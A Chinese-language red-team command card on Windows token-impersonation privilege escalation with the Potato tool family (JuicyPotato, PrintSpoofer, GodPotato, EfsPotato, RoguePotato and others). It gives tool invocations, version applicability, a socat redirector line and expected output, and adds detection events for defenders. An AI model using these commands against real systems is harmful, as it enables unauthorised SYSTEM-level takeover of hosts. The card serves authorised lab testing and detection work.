# Windows 令牌与 Potato 家族（R-PE-01）

服务：Windows 本地特权提升（SeImpersonate/SeAssignPrimaryToken 令牌模拟） ｜ 端口：—（本地 DCOM/RPC/命名管道，按家族用到 135 以外的高位监听端口） ｜ 动作：核对当前令牌是否具备模拟类特权，按系统版本选择 Potato 家族并验证失败输出 | 工具：`whoami`、`JuicyPotato`、`JuicyPotatoNG`、`PrintSpoofer`、`GodPotato`、`RoguePotato`、`EfsPotato`、`SweetPotato` ｜ 适用系统与版本：Windows 10/11、Server 2016–2022（各家族支持区间见正文）；靶场实测 Windows 10 Pro for Workstations 10.0.19045 ｜ 前提：已取得低权服务会话且具备 SeImpersonatePrivilege 或 SeAssignPrimaryTokenPrivilege；仅在授权隔离靶场执行，不针对生产主机 ｜ 占位符：`<LISTEN_PORT>`、`<CMD>`、`<REMOTE_IP>` ｜ 证据状态：靶场实测

## 前提：特权与版本

`whoami /priv | findstr /i "SeImpersonate SeAssignPrimaryToken"`
条件：在低权服务账户（IIS 应用池、MSSQL 服务账户、计划任务服务账户等）会话中确认是否持有模拟类特权时使用。
作用：`whoami /priv` 列出当前令牌特权，`findstr /i` 过滤两行；出现 `SeImpersonatePrivilege` 或 `SeAssignPrimaryTokenPrivilege` 即为 Potato 家族适用前提，普通交互用户默认没有。
`whoami /groups | findstr /i "Mandatory"`
条件：确认当前会话完整性级别、判断是否已经以高完整性管理员运行（无需再提权）时使用。
作用：输出 `Mandatory Label\Medium Mandatory Level` 说明是 UAC 过滤后的中完整性令牌，才需要提权；若已是 `High Mandatory Level` 应先确认现有权限而非继续执行。
`cmd /c ver`
条件：确认 Windows 内部版本号、对应 Potato 家族与补丁区间时使用。
作用：输出 `Microsoft Windows [Version 10.0.<build>]`；Windows 10 1809/Server 2019 之后 BITS CLSID 失效，需要改用 PrintSpoofer、GodPotato 或 EfsPotato 等路径。

## JuicyPotato 与 JuicyPotatoNG

`JuicyPotato.exe -z -t * -l <LISTEN_PORT>`
条件：在不执行命令的前提下测试当前令牌能否伪造 SYSTEM 令牌并看到模拟结果时使用（JuicyPotato 的 `-z` 测试模式）。
作用：`-z` 只打印获取到的令牌用户而不启动进程；`-t *` 自动尝试 t/u 两种令牌类型；`-l` 指定本地 COM 监听端口。适用于 Windows 10 1803 及更早、Server 2016 等 BITS CLSID 可用的版本。
`JuicyPotato.exe -t t -p <CMD> -l <LISTEN_PORT>`
条件：确认 DCOM 令牌模拟可用后，以 SYSTEM 令牌启动指定命令时使用。
作用：`-t t` 使用 `CreateProcessWithTokenW`（需要 SeImpersonate），`-p` 为要启动的可执行路径；失败常见输出 `[-] CreateProcessWithTokenW ... 1314`（权限不足）或 `COM port creation failed`（端口占用/被拦截）。
`JuicyPotatoNG.exe -t * -p <CMD>`
条件：目标为 Windows 10 1809+/Server 2019+/2022、原 JuicyPotato 的 BITS CLSID 已不可用时使用。
作用：JuicyPotatoNG 改用默认 CLSID `{854A20FB-2D44-457D-992F-EF13785D2B51}`（PrintNotify）并默认监听 10247；`-t *` 自动选择令牌类型，`-w` 可切换 bridge 模式在回环端口收发。

## PrintSpoofer、GodPotato 与 EfsPotato

`PrintSpoofer.exe -c <CMD>`
条件：目标打印后台处理程序（Spooler）处于运行状态、Windows 10 21H2 之前或 Server 2019 之前版本时使用。
作用：`-c` 为要执行的命令；通过 NamedPipe 诱导 `spoolsv.exe` 以 SYSTEM 连接并模拟其令牌；成功输出 `[+] Found privilege: SeImpersonatePrivilege`、`[+] Named pipe listening...`、`[+] CreateProcessAsUser() OK`；Spooler 已停用或已打 21H2/Server 2022 缓解补丁时报 `[-] CreateProcessAsUser() failed`。
`GodPotato.exe -cmd "<CMD>"`
条件：PrintSpoofer 因 Spooler 修复失效、但仍有 SeImpersonate 的 Windows 8–11、Server 2012–2022 上使用。
作用：`-cmd` 为完整命令行（含空格时用引号包裹）；利用 rpcss DCOM oxid 解析缺陷返回 SYSTEM 令牌；输出 `[+] GodPotato Invoke Successful` 与命令回显，失败时显示 `ExCreateCallback` 或 RPC 错误。
`EfsPotato.exe "<CMD>" lsarpc`
条件：SeImpersonate 可用、Spooler 不可用且 DCOM 路径被拦截，需要走 EFS RPC 强制认证时使用。
作用：第一个参数为要执行命令，第二个参数选命名管道（默认 `lsarpc`，可选 `efsrpc`/`samr`/`lsass`/`netlogon`）；输出 `[+] Got SYSTEM token` 与命令结果；源码用 `csc.exe EfsPotato.cs -nowarn:1691,618` 编译。

## RoguePotato 与 SweetPotato（需辅助监听）

`RoguePotato.exe -r <REMOTE_IP> -e "<CMD>" -l <LISTEN_PORT>`
条件：需要把 DCOM 的 OXID 解析重定向到受控主机（重定向器）时使用；本机 135 被占用或目标不在本地网络时。
作用：`-r` 指定可接收 OXID 请求的远程重定向器 IP，`-e` 为要执行的命令，`-l` 为本地监听端口；重定向器需把 135 转发到该端口（如 socat TCP-LISTEN:135,fork TCP:<TARGET_IP>:<LISTEN_PORT>）；成功输出 `[+] Exploit completed`，失败见 `[-] RogueOxidResolver RPC server started` 后无令牌。
`SweetPotato.exe -e PrintSpoofer -p <CMD>`
条件：在一台主机上统一测试多种 Potato 路径（DCOM、WinRM、EfsRpc、PrintSpoofer）时使用。
作用：`-e` 选择利用方式，`-p` 为程序，`-a` 传参数，`-l` 指定监听端口（默认 6666），`-m` 选择 Auto/User/Thread 令牌模拟方式；输出 `[+] Exploit completed` 并回显命令，失败时逐方法打印原因，便于判断哪条路径被补丁封堵。

## 预期输出与失败分支

- 无 SeImpersonate/SeAssignPrimaryToken：各家族在启动阶段即报 `1314`（`A required privilege is not held by the client`）或 `OpenProcessToken failed`，不要误判为补丁封堵。
- Port 占用：`COM port creation failed`、`listen failed`、`Address already in use` 表示 `-l` 指定的高位端口已被占用，换端口后重试；不是目标防御。
- 版本不匹配：JuicyPotato 在 Windows 10 1809+ 报 `[-] Failed to create process ... 1314` 或无法从 BITS 获得令牌；PrintSpoofer 在 Spooler 已停用或 21H2+ 报 `CreateProcessAsUser() failed`。
- 杀软/EDR 拦截：常见为工具落地即被删除、命名管道监听被阻断（`Named pipe listening...` 后无 `CreateProcessAsUser() OK`），应结合进程/管道事件判断。
- `-z` 测试模式成功只说明令牌模拟路径可用；后续命令仍需替换 `<CMD>` 并核对其是否以 `nt authority\system` 输出。

## 判读要点

- 先在低权会话确认特权与系统版本，再选家族；不同家族的失败输出对应不同原因：特权缺失、端口冲突、CLSID/补丁失效、Spooler 停止，逐项排除。
- 不要在同一端口连续起多个 Potato 进程；每轮测试前确认无残留监听与进程，结束后按「相关」清理。
- 靶场只做只读核对时，用 `whoami /priv`、`whoami /groups` 与 `ver` 即可确认适用性；实际利用命令仅在授权隔离靶场执行。

## 对应检测观测

- Sysmon 1（进程创建）记录 Potato 家族二进制或 `cmd.exe /c <CMD>` 由服务账户（IIS/IIS AppPool、MSSQL 服务账户）发起；Sysmon 17/18（命名管道创建/连接）可覆盖 PrintSpoofer/GodPotato 的管道名。
- Security 4688（进程创建，需命令行审计）、4672（指派新登录特权）、4624/4648 可关联服务账户异常派生 SYSTEM 进程；Security 4697/7045 覆盖服务安装变体。
- 检测映射见 [NTLM 与认证中继检测映射](../../NTLM与认证中继/检测映射.md) 与 [令牌与权限模型检测映射](../../令牌与权限模型/检测映射.md)；Sigma 进程创建规则见 [Sigma 规则](../../../../检测响应/Sigma规则/README.md)。
- 相关：既有只读枚举卡 [Windows令牌.md](Windows令牌.md)、[服务与安装器.md](服务与安装器.md)，周边命令见 [UAC绕过.md](UAC绕过.md)；版本与补丁核对依据 [Windows 审计证据](../../../../检测响应/Windows审计证据/README.md)。

## 相关

- 前置命令卡：[Windows令牌.md](Windows令牌.md)、[服务与安装器.md](服务与安装器.md)、[Linux内核与容器.md](Linux内核与容器.md)
- 代码卡：[漏洞与中继提权.md](../../代码卡/漏洞与中继提权.md)、[Linux新链.md](../../代码卡/Linux新链.md)、[代码卡/README.md](../../代码卡/README.md)
- 机制正文：[令牌与权限模型](../../令牌与权限模型/README.md)、[LSASS 保护与凭据读取](../../LSASS保护与凭据读取/README.md)、[Kerberos 攻击族](../../Kerberos攻击族/README.md)
- 检测材料：[Windows 审计证据](../../../../检测响应/Windows审计证据/README.md)、[Sysmon 日志采集](../../../../检测响应/Sysmon日志采集/README.md)、[Sigma 规则](../../../../检测响应/Sigma规则/README.md)
- 目录索引：[提权命令卡/README.md](README.md)、[命令卡/README.md](../README.md)

## 来源与许可

库内出处：项目补写（MIT）；元数据与只读核对来自隔离靶场 Windows 10 实测（无 SeImpersonate/SeAssignPrimaryToken、中完整性令牌），各家族参数按上游公开文档（JuicyPotato、JuicyPotatoNG、PrintSpoofer、GodPotato、RoguePotato、EfsPotato、SweetPotato 的 README 与 `--help`）整理，未在靶场执行利用。
